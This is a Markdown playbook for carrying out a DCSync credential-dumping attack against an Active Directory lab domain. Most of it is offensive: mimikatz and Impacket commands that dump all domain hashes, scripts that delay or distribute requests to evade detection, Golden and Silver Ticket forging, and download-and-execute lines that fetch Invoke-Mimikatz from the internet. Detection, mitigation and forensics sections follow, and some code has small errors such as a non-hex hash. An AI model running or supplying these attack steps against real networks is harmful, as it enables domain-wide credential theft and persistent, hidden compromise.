# DCSync Attack Scenario

## Overview
DCSync is a sophisticated attack technique that exploits the Directory Replication Service (DRS) remote protocol to retrieve password data from a domain controller. This attack simulates the behavior of a domain controller to request user credentials from another domain controller.

## Attack Methodology

### Prerequisites
- User account with replication permissions:
  - **Replicating Directory Changes** permission
  - **Replicating Directory Changes All** permission
  - **Replicating Directory Changes In Filtered Set** permission
- Or membership in privileged groups:
  - Domain Admins
  - Enterprise Admins
  - Administrators

### Technical Background
DCSync leverages the GetNCChanges function of the DRS protocol, which is normally used for legitimate domain controller replication. The attack mimics a domain controller requesting updates from another DC.

## Attack Execution

### Step 1: Verify Prerequisites
```powershell
# Check current user privileges
whoami /groups
whoami /priv

# Check if user has replication rights
Get-ADUser $env:USERNAME -Properties memberof | Select-Object -ExpandProperty memberof

# Alternative check using PowerView
Get-DomainUser $env:USERNAME | Select-Object memberof
```

### Step 2: Reconnaissance - Target Selection
```powershell
# Identify high-value targets
Get-ADUser -Filter {adminCount -eq 1} | Select-Object Name, SamAccountName, LastLogonDate

# Find service accounts
Get-ADUser -Filter {ServicePrincipalName -ne "$null"} | Select-Object Name, SamAccountName

# Locate the krbtgt account (most critical)
Get-ADUser krbtgt -Properties *
```

### Step 3: DCSync Execution

#### Using Mimikatz (Primary Method)
```cmd
# DCSync all domain users
mimikatz "lsadump::dcsync /domain:adlab.local /all"

# DCSync specific user (recommended for stealth)
mimikatz "lsadump::dcsync /domain:adlab.local /user:administrator"

# DCSync the krbtgt account (for Golden Ticket creation)
mimikatz "lsadump::dcsync /domain:adlab.local /user:krbtgt"

# DCSync with specific domain controller
mimikatz "lsadump::dcsync /domain:adlab.local /dc:DC01.adlab.local /user:administrator"

# Export to file
mimikatz "lsadump::dcsync /domain:adlab.local /user:administrator" "exit" > dcsync_output.txt
```

#### Using Impacket secretsdump
```bash
# DCSync all users
secretsdump.py adlab.local/administrator:password@192.168.1.10

# DCSync specific user
secretsdump.py adlab.local/administrator:password@192.168.1.10 -just-dc-user administrator

# Use NTLM hash instead of password
secretsdump.py adlab.local/administrator@192.168.1.10 -hashes aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0

# Output to file
secretsdump.py adlab.local/administrator:password@192.168.1.10 -outputfile dcsync_results
```

#### Using PowerShell Empire
```powershell
# Load PowerShell Empire module
(New-Object Net.WebClient).DownloadString("https://raw.githubusercontent.com/EmpireProject/Empire/master/data/module_source/credentials/Invoke-Mimikatz.ps1") | IEX

# Execute DCSync
Invoke-Mimikatz -Command '"lsadump::dcsync /domain:adlab.local /user:administrator"'

# DCSync all users
Invoke-Mimikatz -Command '"lsadump::dcsync /domain:adlab.local /all"'
```

### Step 4: Advanced DCSync Techniques

#### Stealth DCSync (Targeted Approach)
```python
#!/usr/bin/env python3
"""
Automated DCSync with stealth considerations
"""
import subprocess
import time
import random

def stealth_dcsync(domain, username, password, dc_ip, targets):
    """
    Perform DCSync with delays to avoid detection
    """
    results = {}
    
    for target in targets:
        print(f"[+] DCSync targeting: {target}")
        
        # Random delay between 30-120 seconds
        delay = random.randint(30, 120)
        print(f"[*] Waiting {delay} seconds...")
        time.sleep(delay)
        
        # Execute DCSync
        cmd = f"secretsdump.py {domain}/{username}:{password}@{dc_ip} -just-dc-user {target}"
        result = subprocess.run(cmd.split(), capture_output=True, text=True)
        
        if result.returncode == 0:
            results[target] = result.stdout
            print(f"[+] Successfully extracted {target} credentials")
        else:
            print(f"[-] Failed to extract {target} credentials")
    
    return results

# High-value targets
targets = ['administrator', 'krbtgt', 'adm_backup', 'service_sql']
results = stealth_dcsync('adlab.local', 'admin', 'password123', '192.168.1.10', targets)
```

#### DCSync with Kerberos Authentication
```bash
# Get Kerberos ticket first
kinit administrator@ADLAB.LOCAL

# Use Kerberos authentication for DCSync
secretsdump.py adlab.local/administrator@DC01.adlab.local -k -no-pass

# DCSync specific user with Kerberos
secretsdump.py adlab.local/administrator@DC01.adlab.local -k -no-pass -just-dc-user krbtgt
```

## Post-Exploitation Activities

### Password Hash Analysis
```python
#!/usr/bin/env python3
"""
Analyze DCSync results for weak passwords
"""
import hashlib
import binascii

def analyze_ntlm_hashes(hash_file):
    """
    Analyze NTLM hashes for common patterns
    """
    common_hashes = {
        '31d6cfe0d16ae931b73c59d7e0c089c0': 'blank_password',
        'aad3b435b51404eeaad3b435b51404ee': 'blank_lm_hash',
        '7bf00dddc2b1e8b4d8f7b9a7a8b0e0c2': 'password',
        '5b8b9f8b7a8c9d8e7f6a5b4c3d2e1f0': 'Password123'
    }
    
    with open(hash_file, 'r') as f:
        for line in f:
            if ':' in line and len(line.strip()) > 30:
                parts = line.split(':')
                if len(parts) >= 4:
                    username = parts[0]
                    ntlm_hash = parts[3].lower()
                    
                    if ntlm_hash in common_hashes:
                        print(f"[!] Weak password found: {username} - {common_hashes[ntlm_hash]}")

# Usage
analyze_ntlm_hashes('dcsync_results.ntds')
```

### Golden Ticket Creation
```cmd
# Create Golden Ticket using krbtgt hash from DCSync
mimikatz "kerberos::golden /user:administrator /domain:adlab.local /sid:S-1-5-21-1234567890-987654321-1122334455 /krbtgt:a9b30e5b0dc65a1f4a5c89e1c7b8d9e2 /ticket:golden.kirbi"

# Inject the Golden Ticket
mimikatz "kerberos::ptt golden.kirbi"

# Verify access
dir \\DC01.adlab.local\c$
```

### Silver Ticket Creation
```cmd
# Create Silver Ticket for specific service using service account hash
mimikatz "kerberos::golden /user:administrator /domain:adlab.local /sid:S-1-5-21-1234567890-987654321-1122334455 /target:SQL01.adlab.local /service:MSSQLSvc /rc4:b8c9d0e1f2a3b4c5d6e7f8g9h0i1j2k3 /ticket:silver.kirbi"
```

## Advanced Evasion Techniques

### 1. Distributed DCSync
```python
#!/usr/bin/env python3
"""
Distribute DCSync across multiple compromised accounts
"""
import threading
import time

def distributed_dcsync(accounts, targets):
    """
    Use multiple accounts to perform DCSync
    """
    def dcsync_worker(account, target):
        username, password = account.split(':')
        cmd = f"secretsdump.py adlab.local/{username}:{password}@192.168.1.10 -just-dc-user {target}"
        subprocess.run(cmd.split())
    
    threads = []
    for i, target in enumerate(targets):
        account = accounts[i % len(accounts)]  # Round-robin through accounts
        thread = threading.Thread(target=dcsync_worker, args=(account, target))
        threads.append(thread)
        thread.start()
        time.sleep(10)  # Stagger requests
    
    for thread in threads:
        thread.join()

# Usage
compromised_accounts = ['user1:pass1', 'user2:pass2', 'user3:pass3']
target_users = ['administrator', 'krbtgt', 'service_account']
distributed_dcsync(compromised_accounts, target_users)
```

### 2. Time-Based Evasion
```bash
#!/bin/bash
# DCSync during off-hours to blend with legitimate replication

# Check if it's business hours (8 AM - 6 PM)
current_hour=$(date +%H)
if [ $current_hour -gt 8 ] && [ $current_hour -lt 18 ]; then
    echo "Business hours detected, waiting..."
    sleep 3600  # Wait 1 hour
fi

# Execute DCSync
secretsdump.py adlab.local/administrator:password@192.168.1.10 -just-dc-user krbtgt
```

## Detection and Monitoring

### Event Log Signatures
```powershell
# Monitor for DCSync activity (Event ID 4662)
Get-WinEvent -FilterHashtable @{
    LogName='Security'
    ID=4662
} | Where-Object {
    $_.Message -match "Replicating Directory Changes" -or
    $_.Message -match "1131f6aa-9c07-11d1-f79f-00c04fc2dcd2" -or
    $_.Message -match "1131f6ad-9c07-11d1-f79f-00c04fc2dcd2"
}

# Check for unusual replication requests
Get-WinEvent -FilterHashtable @{
    LogName='Directory Service'
    ID=4928
} | Where-Object {
    $_.Message -match "GetNCChanges"
}
```

### Network-Based Detection
```bash
# Monitor for DRS traffic (port 135 and dynamic RPC)
tcpdump -i eth0 -s 0 -w drs_traffic.pcap port 135

# Analyze DRS requests in Wireshark
tshark -r drs_traffic.pcap -Y "dcerpc.opnum == 3" -T fields -e ip.src -e ip.dst -e dcerpc.time

# Monitor for GetNCChanges requests
tshark -r drs_traffic.pcap -Y "dcerpc.request and dcerpc.opnum == 3"
```

### Splunk Detection Queries
```spl
# DCSync detection query
index=wineventlog EventCode=4662 
| search Object_Type="domainDNS" AND (Access_Mask="0x100" OR Access_Mask="0x40000")
| stats count by Account_Name, Object_Name, src_ip
| where count > 1

# Replication rights abuse
index=wineventlog EventCode=4662
| search Access_Mask="0x100" OR Access_Mask="0x40000"
| search Object_Type="domainDNS"
| eval is_dcsync=if(match(Properties, "1131f6a[ad]-9c07-11d1-f79f-00c04fc2dcd2"), "Yes", "No")
| where is_dcsync="Yes"
| stats count by Account_Name, Computer_Name
```

### Custom PowerShell Detection
```powershell
# Real-time DCSync monitoring script
$ScriptBlock = {
    Register-WmiEvent -Query "SELECT * FROM Win32_NTLogEvent WHERE LogFile = 'Security' AND EventCode = 4662" -Action {
        $Event = $Event.SourceEventArgs.NewEvent
        $Message = $Event.Message
        
        if ($Message -match "1131f6aa-9c07-11d1-f79f-00c04fc2dcd2" -or 
            $Message -match "1131f6ad-9c07-11d1-f79f-00c04fc2dcd2") {
            
            $Alert = @{
                TimeGenerated = $Event.TimeGenerated
                EventCode = $Event.EventCode
                AccountName = ($Message | Select-String "Account Name:\s+(.+)" | % {$_.Matches.Groups[1].Value})
                AccessMask = ($Message | Select-String "Access Mask:\s+(.+)" | % {$_.Matches.Groups[1].Value})
                Severity = "Critical"
                Description = "Potential DCSync attack detected"
            }
            
            # Send alert (customize based on your alerting system)
            Send-MailMessage -To "soc@company.com" -Subject "DCSync Alert" -Body ($Alert | ConvertTo-Json)
            Write-EventLog -LogName Application -Source "SecurityMonitor" -EventId 1001 -Message ($Alert | ConvertTo-Json)
        }
    }
}

Start-Job -ScriptBlock $ScriptBlock
```

## Mitigation Strategies

### 1. Permission Hardening
```powershell
# Audit current replication permissions
Get-ADUser -Filter * -Properties * | Where-Object {$_.nTSecurityDescriptor -match "1131f6aa-9c07-11d1-f79f-00c04fc2dcd2"}

# Remove unnecessary replication permissions
$Identity = "CN=BackupUser,OU=ServiceAccounts,DC=adlab,DC=local"
$ACL = Get-ACL "AD:\$Identity"
$ACL.RemoveAccessRule($ReplicationACE)
Set-ACL "AD:\$Identity" $ACL

# Implement Protected Users group
Add-ADGroupMember -Identity "Protected Users" -Members "Domain Admins", "Enterprise Admins"
```

### 2. Enhanced Monitoring
```powershell
# Enable advanced auditing for directory service access
auditpol /set /subcategory:"Directory Service Access" /success:enable /failure:enable

# Configure SACL for sensitive objects
$ObjectPath = "AD:\CN=Domain System Volume,CN=File Replication Service,CN=System,DC=adlab,DC=local"
$ACL = Get-ACL $ObjectPath
$AuditRule = New-Object System.DirectoryServices.ActiveDirectoryAuditRule(
    [System.Security.Principal.SecurityIdentifier]"S-1-1-0",
    [System.DirectoryServices.ActiveDirectoryRights]::GenericRead,
    [System.Security.AccessControl.AuditFlags]::Success
)
$ACL.SetAuditRule($AuditRule)
Set-ACL $ObjectPath $ACL
```

### 3. Network Segmentation
```bash
# Restrict RPC access to domain controllers
iptables -A INPUT -p tcp --dport 135 -s 192.168.1.0/24 -j ACCEPT
iptables -A INPUT -p tcp --dport 135 -j DROP

# Monitor RPC port range
netstat -an | grep :135 | wc -l
```

### 4. Honeypot Detection
```powershell
# Create honeypot user with replication rights
New-ADUser -Name "DC-Backup-Service" -UserPrincipalName "dc-backup@adlab.local" -Path "OU=ServiceAccounts,DC=adlab,DC=local"

# Grant replication rights to honeypot (monitor for access)
# Set up alerting when this account is used
```

## Forensic Analysis

### Memory Analysis
```bash
# Extract DCSync artifacts from memory dump
volatility -f memory.raw --profile=Win10x64_19041 pslist | grep -E "(mimikatz|secretsdump)"

# Check for loaded DLLs
volatility -f memory.raw --profile=Win10x64_19041 dlllist -p <pid>

# Extract command line history
volatility -f memory.raw --profile=Win10x64_19041 cmdline
```

### Network Forensics
```bash
# Analyze DCSync network traffic
tshark -r network.pcap -Y "dcerpc.opnum == 3" -T fields -e frame.time -e ip.src -e ip.dst

# Extract DRS protocol details
tshark -r network.pcap -Y "dcerpc.opnum == 3" -V
```

## Tools and Utilities

### Offensive Tools
```bash
# Mimikatz - Primary DCSync tool
# Usage: mimikatz "lsadump::dcsync /domain:target.local /user:username"

# Impacket secretsdump - Python alternative
pip3 install impacket
secretsdump.py domain/user:pass@dc-ip

# PowerSploit - PowerShell framework
IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Exfiltration/Invoke-Mimikatz.ps1')
```

### Detection Tools
```bash
# Sigma rules for DCSync
# https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/security/win_dcsync.yml

# Splunk Add-ons
# Microsoft Windows Add-on for Splunk
# Splunk Security Essentials

# Custom PowerShell monitoring
# Real-time event monitoring scripts
```

## Remediation Checklist

### Immediate Actions
- [ ] Change passwords for all high-privilege accounts
- [ ] Reset krbtgt password twice (wait 10 hours between resets)
- [ ] Revoke unnecessary replication permissions
- [ ] Enable advanced audit logging
- [ ] Implement network monitoring

### Long-term Improvements
- [ ] Deploy EDR solutions on all endpoints
- [ ] Implement SIEM with DCSync detection rules
- [ ] Regular access reviews for replication permissions
- [ ] Network segmentation for critical infrastructure
- [ ] User and Entity Behavior Analytics (UEBA)

## References
1. [MITRE ATT&CK - T1003.006](https://attack.mitre.org/techniques/T1003/006/)
2. [Microsoft: How to grant replicating directory changes permissions](https://docs.microsoft.com/en-us/windows-server/identity/ad-ds/manage/powershell/introduction-to-active-directory-replication-and-topology-management-using-windows-powershell)
3. [Mimikatz DCSync Documentation](https://github.com/gentilkiwi/mimikatz/wiki/module-~-lsadump)
4. [Impacket secretsdump](https://github.com/SecureAuthCorp/impacket/blob/master/examples/secretsdump.py)
5. [Detecting DCSync Attacks](https://www.microsoft.com/security/blog/2021/11/16/detecting-and-preventing-lsass-credential-dumping-attacks/)
